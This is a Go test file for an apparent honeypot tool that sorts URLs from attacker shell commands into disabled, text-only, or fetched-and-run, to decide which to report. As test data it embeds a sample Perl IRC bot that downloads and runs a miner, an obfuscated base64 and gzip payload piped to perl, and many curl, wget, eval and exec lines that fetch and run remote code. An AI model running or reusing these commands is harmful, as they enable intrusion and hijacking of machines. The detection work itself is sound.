package main

import (
	"os"
	"path/filepath"
	"strings"
	"testing"
	"time"
)

// An IRC bot asks a web page for a name to use, and one of the lines is switched off.
const textBot = `#!/usr/bin/perl
use Socket;
sub getnick {
  #my $n = &_get("http://names.example.com/names.txt");
  return "x".int(rand(9000));
}
sub getident {
  my $r = &_get("http://www.example.net/pack/idents.php");
  my $chance = int(rand(99000));
  if ($chance > 30) { return $nick; } else { return $r; }
}
sub getname {
  my $r2 = &_get("http://www.example.net/pack/names.php");
  return $r2;
}
$ident = getident();
$real = getname();
sendraw("USER $ident 8 * :$real");
system("cd /tmp; wget http://cdn.example.org/k/miner; chmod +x miner; ./miner");
`

func TestURLIdle(t *testing.T) {
	const u = "http://cdn.example.com/k/list"
	for text, want := range map[string]string{
		// switched off
		"id\n# curl " + u + "\nls":                      "comment",
		"  #my $n = &_get(\"" + u + "\");\n":            "comment",
		"// file_get_contents('" + u + "');":            "comment",
		"# curl " + u + "\ncurl -s " + u + " -o /tmp/x": "",
		"#!/bin/sh\ncurl -s " + u + " -o /tmp/x":        "",
		// text kept in a variable, never run
		`my $r = &_get("` + u + `"); print $r;`:                   "text",
		"IP=$(curl -s " + u + "); echo $IP":                       "text",
		"\x00\x1f junk of a wrong layer\nIP=$(curl -s " + u + ")": "text",
		"IP=`wget -qO- " + u + "`; echo $IP":                      "text",
		"ip = requests.get('" + u + "').text\nsend(ip)":           "text",
		"sub n { return &_get(\"" + u + "\"); }\n$nick = n();":    "text",
		// run, written or used to fetch more: still offered
		"X=$(curl -s " + u + "); eval \"$X\"":                     "",
		"X=$(curl -s " + u + "); echo \"$X\" | sh":                "",
		"X=$(curl -s " + u + "); echo \"$X\" > /tmp/a":            "",
		"X=$(curl -s " + u + "); $X":                              "",
		"X=$(curl -s " + u + "); Y=$X; bash -c \"$Y\"":            "",
		"X=$(curl -s " + u + "); curl http://$X/a -o a":           "",
		"X=$(curl -s " + u + " -o /tmp/a)":                        "",
		"X=$(curl -s " + u + " | sh)":                             "",
		"X=$(wget " + u + "); ls":                                 "",
		"sub n { return &_get(\"" + u + "\"); }\neval(n());":      "",
		"my $r = getstore(\"" + u + "\", \"/tmp/a\");":            "",
		"code = requests.get('" + u + "').text\nexec(code)":       "",
		"data = get('" + u + "')\nopen('/tmp/a','w').write(data)": "",
		"my $r = &_get(\"" + u + "\"); &save_it($r);":             "",
		"my $r = &_get(\"" + u + "\"); print F $r;":               "",
		"wget " + u:                      "",
		"curl -s " + u + " | grep -c sh": "",
		"my $r = &_get(\"" + u + "\"); print $r;\nsystem('wget " + u + "');": "",
	} {
		if got := urlIdle(text, u); got != want {
			t.Errorf("%q: got %q, want %q", text, got, want)
		}
	}
	// a program is no list, whatever holds it
	if got := urlIdle("X=$(curl -s http://a.example.com/x.sh); echo $X", "http://a.example.com/x.sh"); got != "" {
		t.Errorf("a script: %q", got)
	}
}

func TestLabLeavesOutPlainText(t *testing.T) {
	fakeURLhaus(t)
	b := urlBrain(t, "9.9.9.9")
	line := "printf %s " + b64(gz(textBot)) + " | base64 -d | gzip -d | perl -"
	const names, idents, realNames, miner = "http://names.example.com/names.txt", "http://www.example.net/pack/idents.php", "http://www.example.net/pack/names.php", "http://cdn.example.org/k/miner"
	b.mu.Lock()
	defer b.mu.Unlock()
	b.seeURLs("ssh", "9.9.9.9", line)
	now := time.Now()
	for u, want := range map[string]string{names: "comment", idents: "text", realNames: "text", miner: ""} {
		n := b.S.URLInfo[u]
		if n == nil || n.Idle != want {
			t.Fatalf("%s: %+v, want %q", u, n, want)
		}
		if n.canSend(u, now) != (want == "") || n.canShoot(u, now) != (want == "") {
			t.Errorf("%s can be reported: %v %v", u, n.canSend(u, now), n.canShoot(u, now))
		}
	}
	if v, st := b.downViews(now); len(v) != 1 || v[0].URL != miner || st.Waiting != 1 {
		t.Errorf("the lab offers %+v %+v", v, st)
	}
	why := map[string]string{}
	for _, v := range b.urlViews(b.S.Profiles["9.9.9.9"]) {
		why[v.URL] = v.Why
	}
	if !strings.Contains(why[names], "switched off") || !strings.Contains(why[idents], "reads text") {
		t.Errorf("the dossier says %q", why)
	}
	// URLhaus knows better
	b.S.URLInfo[idents].Listed = "online"
	if v, _ := b.downViews(now); len(v) != 2 {
		t.Errorf("a listed one is shown: %+v", v)
	}
	b.S.URLInfo[idents].Listed = ""
	// somebody else downloads it for real
	b.seeURLs("ssh", "9.9.9.9", "wget "+idents+" -O /tmp/x; sh /tmp/x")
	if n := b.S.URLInfo[idents]; n.Idle != "" || !n.canSend(idents, now) {
		t.Errorf("used for real: %+v", n)
	}
	b.seeURLs("ssh", "9.9.9.9", line)
	if n := b.S.URLInfo[idents]; n.Idle != "" {
		t.Errorf("once real, always real: %+v", n)
	}
}

// The three addresses an older version offered are set right from the logs, unless
// the logs no longer hold every use of them.
func TestOldLogsFindPlainText(t *testing.T) {
	b := testBrain(t)
	dir := t.TempDir()
	b.cfg.BeelzebubLog, b.cfg.LuresLog = filepath.Join(dir, "shell.log"), ""
	line := "printf %s " + b64(gz(textBot)) + " | base64 -d | gzip -d | perl -"
	os.WriteFile(b.cfg.BeelzebubLog, []byte(labShellLine(labT0, "9.9.9.9", line)), 0o640)
	at := func(d time.Duration) string { return labT0.Add(d).UTC().Format(time.RFC3339) }
	const idents, names, miner = "http://www.example.net/pack/idents.php", "http://www.example.net/pack/names.php", "http://cdn.example.org/k/miner"
	b.mu.Lock()
	b.profile("9.9.9.9")
	b.S.URLInfo = map[string]*urlNote{
		idents: {First: at(2 * time.Second), Used: at(2 * time.Second), Seen: at(2 * time.Second), Hidden: true},
		names:  {First: at(-48 * time.Hour), Used: at(0), Seen: at(0), Hidden: true},
	}
	b.mu.Unlock()
	b.oldURLs()
	b.mu.Lock()
	defer b.mu.Unlock()
	for u, want := range map[string]string{idents: "text", names: "", miner: ""} {
		if n := b.S.URLInfo[u]; n == nil || n.Idle != want {
			t.Errorf("%s: %+v, want %q", u, n, want)
		}
	}
}
